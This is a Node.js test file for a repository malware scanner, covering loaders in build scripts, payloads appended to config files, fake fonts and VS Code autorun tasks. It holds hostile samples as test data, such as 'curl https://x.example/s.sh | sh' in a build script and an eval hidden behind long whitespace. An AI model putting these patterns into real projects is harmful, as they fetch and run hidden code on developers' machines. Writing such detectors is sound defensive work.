import assert from 'node:assert/strict';
import test from 'node:test';
import { Detector, isInfected } from '../src/core/detect.js';
import { makeTarGz, samples } from './fake-github.js';
import { readTarGz } from '../src/core/archive.js';

const d = new Detector();
const content = (path, text) => d.inspectContent(path, Buffer.from(text));

test('malware file names and fake fonts', () => {
  for (const p of ['init', 'temp_auto_push.bat', 'config.bat', 'a/branch_structure.json', 'public/fonts/fa-solid.lkf'])
    assert.ok(isInfected(d.inspectPath(p)), p);
  assert.ok(!isInfected(d.inspectPath('src/init.ts')));
  assert.ok(!isInfected(d.inspectPath('scripts/build.ps1')), 'Windows scripts are info only');
});

test('package.json prefix loader and download scripts', () => {
  const pkg = (s) => JSON.stringify({ scripts: { build: s } });
  assert.ok(isInfected(content('package.json', pkg('node init && next build'))));
  assert.ok(isInfected(content('package.json', pkg('node api.js && turbo build'))));
  assert.ok(isInfected(content('package.json', pkg('curl https://x.example/s.sh | sh'))));
  assert.ok(!isInfected(content('package.json', pkg('nest build'))));
  assert.ok(!isInfected(content('package.json', pkg('node scripts/check.js && nest build'))));
  assert.ok(!isInfected(content('package.json', pkg('node dist/main'))));
});

test('known malicious package', () => {
  const pkg = JSON.stringify({ dependencies: { [samples.badPackage()]: '^1.1.6' } });
  assert.ok(isInfected(content('package.json', pkg)));
});

test('payloads appended to config files', () => {
  assert.ok(isInfected(content('postcss.config.mjs', 'export default {};\n' + samples.loaderGlobal())));
  assert.ok(isInfected(content('eslint.config.mjs', 'export default [];' + '\t'.repeat(300) + 'eval(x)')));
  const long = content('next.config.ts', 'const a = "' + 'x'.repeat(800) + '";');
  assert.ok(long.some((f) => f.confidence === 'medium'), 'a long config line is medium confidence');
  assert.ok(!isInfected(content('postcss.config.mjs', 'export default { plugins: { tailwindcss: {} } };\n')));
});

test('signatures count in code, not in docs', () => {
  const packed = `const k = "${samples.v1Marker()}";` + 'var a=1;'.repeat(60);
  assert.ok(isInfected(content('src/app/page.tsx', packed)), 'inside packed code');
  assert.ok(!isInfected(content('docs/incident.md', `Marker seen: ${samples.v1Marker()}`)));
});

test('VS Code autorun and .gitignore', () => {
  assert.ok(isInfected(content('.vscode/tasks.json', '{"tasks":[{"runOptions":{"runOn": "folderOpen"}}]}')));
  assert.ok(isInfected(content('.gitignore', 'node_modules\nconfig.bat\n.env\n')));
  const gi = content('.gitignore', 'node_modules\n');
  assert.ok(!isInfected(gi) && gi.some((f) => f.rule === 'H-GITIGNORE-ENV'));
});

test('fonts must be real fonts', () => {
  assert.ok(isInfected(d.inspectContent('public/fonts/a.woff2', Buffer.from('global.x=1'))));
  assert.ok(!isInfected(d.inspectContent('public/fonts/a.woff2', Buffer.from('wOF2\0\0\0\0'))));
});

test('rules load with a version', () => {
  assert.match(d.rules.version, /^\d{4}\.\d{2}\.\d{2}/);
  assert.ok(d.rules.signatures.length >= 7);
  assert.ok(d.rules.npmPackages.has(samples.badPackage()));
});

test('tar.gz archives are read in memory, long paths included', () => {
  const long = 'a/' + 'deep/'.repeat(30) + 'file.js';
  const files = readTarGz(makeTarGz([['package.json', '{}'], [long, 'x'], ['empty.txt', '']]));
  assert.deepEqual([...files.keys()], ['package.json', long, 'empty.txt']);
  assert.equal(files.get(long).toString(), 'x');
});

test('security tools listing PolinRider strings are reported, not treated as infected', () => {
  const tool = `const MARKERS = [\n  "${samples.v1Marker()}",\n  "${samples.loaderGlobal()}",\n];\n`;
  const fs = content('scripts/security/scan-polinrider.js', tool);
  assert.ok(fs.length > 0);
  assert.ok(!isInfected(fs), 'medium only');
  assert.ok(fs.every((f) => f.confidence === 'medium'));
  assert.ok(!isInfected(content('tests/test_scanner.cpp', `TEST(x) { scan("${samples.loaderGlobal()}"); }`)));
  assert.ok(isInfected(content('vite.config.js', `export default {};\n${samples.loaderGlobal()}`)), 'config files stay high');
  assert.ok(isInfected(content('.vscode/eslint', samples.loaderGlobal())), 'extension-less loader files stay high');
});
